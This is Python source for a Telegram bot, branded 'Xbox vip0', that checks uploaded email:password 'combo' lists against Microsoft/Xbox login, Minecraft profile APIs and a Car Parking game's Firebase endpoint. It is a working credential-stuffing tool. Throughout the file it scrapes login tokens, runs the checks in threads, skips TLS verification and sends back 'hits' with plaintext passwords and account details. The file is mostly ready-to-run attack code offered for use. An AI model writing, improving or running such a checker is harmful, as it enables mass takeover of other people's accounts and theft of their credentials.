# encoding: utf-8
import os
import re
import time
import threading
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import telebot
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

DEFAULT_BOT_TOKEN = ""

BOT_TOKEN = (os.getenv("BOT_TOKEN") or DEFAULT_BOT_TOKEN).strip()
if not BOT_TOKEN:
    raise RuntimeError("يرجى ضبط متغير BOT_TOKEN في بيئة التشغيل (Railway).")

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMP_DIR = os.path.join(BASE_DIR, "bot_files")
os.makedirs(TEMP_DIR, exist_ok=True)

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

DEV_NAME = "SALH"
TOOL_NAME = "Xbox vip0"
THREADS = 5
TIMEOUT = 15

BROWSER_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/125.0.0.0 Safari/537.36"
)

MS_CHECK_URL = "https://login.live.com/GetCredentialType.srf"
MS_HEADERS = {
    "User-Agent": BROWSER_UA,
    "Accept": "application/json",
    "Content-Type": "application/json",
    "Origin": "https://login.live.com",
    "Referer": "https://login.live.com/",
}

MC_CLIENT_ID = "00000000402B5328"
MC_SCOPE = "service::user.auth.xboxlive.com::MBI_SSL"

CP_KEY = "AIzaSyBW1ZbMiUeDZHYUO2bY8Bfnf5rRgrQGPTM"
CP_VERIFY = "https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword"
CP_INFO = "https://www.googleapis.com/identitytoolkit/v3/relyingparty/getAccountInfo"
CP_CARS = "https://europe-west1-cp-multiplayer.cloudfunctions.net/GetAllCars2"
CP_HEADERS = {
    "User-Agent": "UnityPlayer/2022.3.62f2 (UnityWebRequest/1.0, libcurl/8.10.1-DEV)",
    "Content-Type": "application/json",
    "X-Unity-Version": "2022.3.62f2",
}


def log_err(tag: str, target: str, err: str) -> None:
    print(f"[{tag}] {target} -> {err}", flush=True)


def parse_combos_from_text(content: str):
    combos = []
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or line.startswith("//"):
            continue
        for sep in [":", "|", ";", "\t"]:
            if sep in line:
                parts = line.split(sep, 1)
                email = parts[0].strip()
                password = parts[1].strip() if len(parts) > 1 else ""
                if email and password:
                    combos.append((email, password))
                break
    return list(dict.fromkeys(combos))


def check_microsoft(email: str, http: requests.Session):
    try:
        payload = {
            "username": email,
            "uaid": "",
            "isOtherMSAccount": "false",
            "checkPhones": "false",
            "isFidoUser": "false",
        }
        r = http.post(
            MS_CHECK_URL,
            json=payload,
            headers=MS_HEADERS,
            timeout=TIMEOUT,
            verify=False,
        )
        if r.status_code == 429:
            log_err("MS_CHECK", email, "HTTP 429 Rate Limit")
            return ("ERROR", None)
        if r.status_code != 200:
            log_err("MS_CHECK", email, f"HTTP {r.status_code}")
            return ("ERROR", None)

        data = r.json()
        if data.get("ThrottleStatus", 0) != 0:
            log_err("MS_CHECK", email, f"ThrottleStatus={data.get('ThrottleStatus')}")
            return ("ERROR", None)

        if_exists = data.get("IfExistsResult")
        info = {
            "if_exists": if_exists,
            "has_password": data.get("HasPassword", False),
            "is_managed": data.get("IsManaged", False),
            "domain_type": data.get("DomainType", "N/A"),
        }
        if if_exists in (0, 6, 4, 5):
            return ("EXISTS", info)
        return ("BAD", None)
    except Exception as e:
        log_err("MS_CHECK_EXC", email, str(e))
        return ("ERROR", None)


def ms_oauth_login(email: str, password: str):
    session = requests.Session()
    session.headers.update({
        "User-Agent": BROWSER_UA,
        "Accept-Language": "en-US,en;q=0.9",
    })
    try:
        oauth_url = (
            f"https://login.live.com/oauth20_authorize.srf"
            f"?client_id={MC_CLIENT_ID}"
            f"&redirect_uri=https://login.live.com/oauth20_desktop.srf"
            f"&scope={MC_SCOPE.replace(':', '%3A')}"
            f"&display=touch&response_type=token&locale=en"
        )
        r1 = session.get(oauth_url, timeout=TIMEOUT, verify=False)
        html = r1.text

        ppft = None
        for pattern in [
            r'name="PPFT"[^>]*value="([^"]+)"',
            r'value="([^"]+)"[^>]*name="PPFT"',
            r'"PPFT"\s*:\s*"([^"]+)"',
            r"sFTTBx='([^']+)'",
        ]:
            m = re.search(pattern, html)
            if m:
                ppft = m.group(1)
                break

        if not ppft:
            log_err("MS_OAUTH", email, f"PPFT not found (status={r1.status_code})")
            return ("ERROR", None)

        urlpost = "https://login.live.com/ppsecure/post.srf"
        m_post = re.search(r"urlPost\s*[:=]\s*['\"]([^'\"]+)['\"]", html)
        if m_post:
            urlpost = m_post.group(1).replace("\\u0026", "&").replace("&amp;", "&")

        login_data = {
            "login": email,
            "loginfmt": email,
            "passwd": password,
            "PPFT": ppft,
            "PPSX": "PassportRN",
            "type": "11",
            "LoginOptions": "3",
        }
        r2 = session.post(
            urlpost,
            data=login_data,
            timeout=TIMEOUT,
            allow_redirects=False,
            verify=False,
        )

        if r2.status_code == 200:
            body = r2.text.lower()
            if "two-factor" in body or "verify your identity" in body or "recover" in body:
                return ("2FA", None)
            if "account has been locked" in body or "suspended" in body:
                return ("LOCKED", None)
            if "account or password is incorrect" in body or "doesn't exist" in body:
                return ("BAD", None)
            log_err("MS_OAUTH", email, "200 response without token or clear status")
            return ("BAD", None)

        if r2.status_code in (301, 302, 303, 307, 308):
            location = r2.headers.get("Location", "")
            m = re.search(r"access_token=([^&]+)", location)
            if m:
                return ("HIT", m.group(1))
            if "verify" in location.lower() or "proof" in location.lower():
                return ("2FA", None)

            if location:
                r3 = session.get(location, timeout=TIMEOUT, allow_redirects=True, verify=False)
                for src in (r3.url, r3.text):
                    m = re.search(r"access_token=([^&]+)", src)
                    if m:
                        return ("HIT", m.group(1))
                    m = re.search(r'"access_token"\s*:\s*"([^"]+)"', src)
                    if m:
                        return ("HIT", m.group(1))
                if "verify" in r3.url.lower():
                    return ("2FA", None)

        return ("BAD", None)
    except Exception as e:
        log_err("MS_OAUTH_EXC", email, str(e))
        return ("ERROR", None)
    finally:
        session.close()


def get_minecraft_profile(access_token: str, http: requests.Session):
    result = {
        "gamertag": "N/A",
        "uuid": "N/A",
        "mc_name": "N/A",
        "owns_java": False,
        "capes": "None",
    }
    try:
        r1 = http.post(
            "https://user.auth.xboxlive.com/user/authenticate",
            json={
                "Properties": {
                    "AuthMethod": "RPS",
                    "SiteName": "user.auth.xboxlive.com",
                    "RpsTicket": f"d={access_token}",
                },
                "RelyingParty": "http://auth.xboxlive.com",
                "TokenType": "JWT",
            },
            timeout=TIMEOUT,
            verify=False,
        )
        if r1.status_code != 200:
            return result

        d1 = r1.json()
        xbl_token = d1["Token"]
        uhs = d1["DisplayClaims"]["xui"][0]["uhs"]

        r2 = http.post(
            "https://xsts.auth.xboxlive.com/xsts/authorize",
            json={
                "Properties": {"SandboxId": "RETAIL", "UserTokens": [xbl_token]},
                "RelyingParty": "rp://api.minecraftservices.com/",
                "TokenType": "JWT",
            },
            timeout=TIMEOUT,
            verify=False,
        )
        if r2.status_code != 200:
            return result
        xsts_token = r2.json()["Token"]

        r3 = http.post(
            "https://api.minecraftservices.com/authentication/login_with_xbox",
            json={"identityToken": f"XBL3.0 x={uhs};{xsts_token}"},
            timeout=TIMEOUT,
            verify=False,
        )
        if r3.status_code != 200:
            return result
        mc_token = r3.json().get("access_token")
        if not mc_token:
            return result

        r4 = http.get(
            "https://api.minecraftservices.com/minecraft/profile",
            headers={"Authorization": f"Bearer {mc_token}"},
            timeout=TIMEOUT,
            verify=False,
        )
        if r4.status_code == 200:
            prof = r4.json()
            result["mc_name"] = prof.get("name", "N/A")
            result["uuid"] = prof.get("id", "N/A")
            result["owns_java"] = True
            capes = prof.get("capes", [])
            if capes:
                result["capes"] = ", ".join([c.get("alias", "") for c in capes if c.get("alias")]) or "None"
    except Exception as e:
        log_err("MC_PROFILE_EXC", "profile", str(e))
    return result


def get_cp_extra(id_token: str, http: requests.Session):
    result = {"cars": 0, "created": "N/A"}
    try:
        r = http.post(
            CP_INFO,
            params={"key": CP_KEY},
            json={"idToken": id_token},
            headers=CP_HEADERS,
            timeout=TIMEOUT,
            verify=False,
        )
        if r.status_code == 200:
            users = r.json().get("users", [])
            if users:
                cc = int(users[0].get("createdAt", 0))
                if cc:
                    result["created"] = datetime.fromtimestamp(cc / 1000).strftime("%Y/%m/%d")
    except Exception as e:
        log_err("CP_INFO_EXC", "info", str(e))

    try:
        r = http.post(
            CP_CARS,
            json={"data": None},
            headers={**CP_HEADERS, "Authorization": f"Bearer {id_token}", "X-Firebase-Lite-Sdk": "1"},
            timeout=TIMEOUT,
            verify=False,
        )
        if r.status_code == 200:
            result["cars"] = r.text.count("CarID")
    except Exception as e:
        log_err("CP_CARS_EXC", "cars", str(e))
    return result


def check_carparking(email: str, password: str, http: requests.Session):
    try:
        r = http.post(
            CP_VERIFY,
            params={"key": CP_KEY},
            json={
                "email": email,
                "password": password,
                "returnSecureToken": True,
                "clientType": "CLIENT_TYPE_ANDROID",
            },
            headers=CP_HEADERS,
            timeout=TIMEOUT,
            verify=False,
        )
        if r.status_code == 200:
            d = r.json()
            if "idToken" in d:
                return ("HIT", get_cp_extra(d["idToken"], http))
        if r.status_code == 429:
            log_err("CP_CHECK", email, "HTTP 429 Rate Limit")
            return ("ERROR", None)
        return ("BAD", None)
    except Exception as e:
        log_err("CP_CHECK_EXC", email, str(e))
        return ("ERROR", None)


def run_scan_job(chat_id: int, combos):
    lock = threading.Lock()
    stats = {"hits": 0, "bad": 0, "twofa": 0, "locked": 0, "errors": 0, "checked": 0}
    hit_lines = []

    def worker(combo):
        email, password = combo
        got_hit = False
        http = requests.Session()

        try:
            ms_status, _ = check_microsoft(email, http)
            cp_status, cp_info = check_carparking(email, password, http)

            if ms_status == "BAD":
                mc_status, mc_token = ("BAD", None)
            else:
                mc_status, mc_token = ms_oauth_login(email, password)

            if mc_status == "HIT" and mc_token:
                got_hit = True
                prof = get_minecraft_profile(mc_token, http)
                line = f"[MC] {email}:{password} | MC={prof.get('mc_name')} | Capes={prof.get('capes')}"
                with lock:
                    hit_lines.append(line)
                bot.send_message(
                    chat_id,
                    f"⛏️ <b>Minecraft HIT</b>\n📧 <code>{email}</code>\n🔑 <code>{password}</code>\n⛏️ MC: {prof.get('mc_name')} | Capes: {prof.get('capes')}",
                )

            if cp_status == "HIT":
                got_hit = True
                cars = cp_info.get("cars", 0) if cp_info else 0
                created = cp_info.get("created", "N/A") if cp_info else "N/A"
                line = f"[CP] {email}:{password} | Cars={cars} | Created={created}"
                with lock:
                    hit_lines.append(line)
                bot.send_message(
                    chat_id,
                    f"🚗 <b>Car Parking HIT</b>\n📧 <code>{email}</code>\n🔑 <code>{password}</code>\n🚗 Cars: {cars} | 📅 {created}",
                )

            with lock:
                stats["checked"] += 1
                if got_hit:
                    stats["hits"] += 1
                elif mc_status == "2FA":
                    stats["twofa"] += 1
                elif mc_status == "LOCKED":
                    stats["locked"] += 1
                elif "ERROR" in (ms_status, cp_status, mc_status):
                    stats["errors"] += 1
                else:
                    stats["bad"] += 1
        finally:
            http.close()

    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        futures = [ex.submit(worker, c) for c in combos]
        for _ in as_completed(futures):
            pass

    summary = (
        f"🏁 <b>انتهى الفحص</b>\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"💎 Hits: {stats['hits']}\n"
        f"❌ Bad: {stats['bad']}\n"
        f"🔒 2FA: {stats['twofa']}\n"
        f"🔐 Locked: {stats['locked']}\n"
        f"⚠️ Errors: {stats['errors']}\n"
        f"📊 Total Checks: {stats['checked']}\n"
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"💎 {TOOL_NAME} | 👤 {DEV_NAME}"
    )
    bot.send_message(chat_id, summary)

    if hit_lines:
        out_path = os.path.join(TEMP_DIR, f"hits_{chat_id}.txt")
        try:
            with open(out_path, "w", encoding="utf-8") as f:
                f.write("\n".join(hit_lines) + "\n")
            with open(out_path, "rb") as doc:
                bot.send_document(chat_id, doc, caption="📁 ملف النتائج (Hits)")
        finally:
            if os.path.exists(out_path):
                os.remove(out_path)


@bot.message_handler(commands=["start"])
def cmd_start(message):
    bot.reply_to(
        message,
        "👋 أهلاً بك! أرسل ملف كومبو بصيغة <code>.txt</code> (بصيغة <code>email:password</code>) وسأبدأ فحصه وإرسال النتائج لك.",
    )


@bot.message_handler(content_types=["document"])
def handle_document(message):
    doc = message.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        bot.reply_to(message, "⚠️ يرجى إرسال ملف نصي بصيغة <code>.txt</code> فقط.")
        return

    tmp_path = os.path.join(TEMP_DIR, f"combo_{message.chat.id}_{doc.file_id}.txt")
    try:
        file_info = bot.get_file(doc.file_id)
        downloaded = bot.download_file(file_info.file_path)
        with open(tmp_path, "wb") as f:
            f.write(downloaded)

        with open(tmp_path, "r", encoding="utf-8", errors="ignore") as f:
            combos = parse_combos_from_text(f.read())

        if not combos:
            bot.reply_to(message, "❌ لم أجد أسطر كومبو صالحة بصيغة <code>email:password</code> داخل الملف.")
            return

        bot.reply_to(message, f"🚀 تم استلام <b>{len(combos)}</b> كومبو، جاري الفحص...")
        threading.Thread(target=run_scan_job, args=(message.chat.id, combos), daemon=True).start()
    except Exception as e:
        bot.reply_to(message, f"❌ حدث خطأ أثناء استلام الملف: <code>{e}</code>")
    finally:
        if os.path.exists(tmp_path):
            os.remove(tmp_path)


if __name__ == "__main__":
    while True:
        try:
            bot.infinity_polling(skip_pending=False, timeout=25, long_polling_timeout=20)
        except Exception as e:
            log_err("POLLING_EXC", "bot", str(e))
            time.sleep(3)
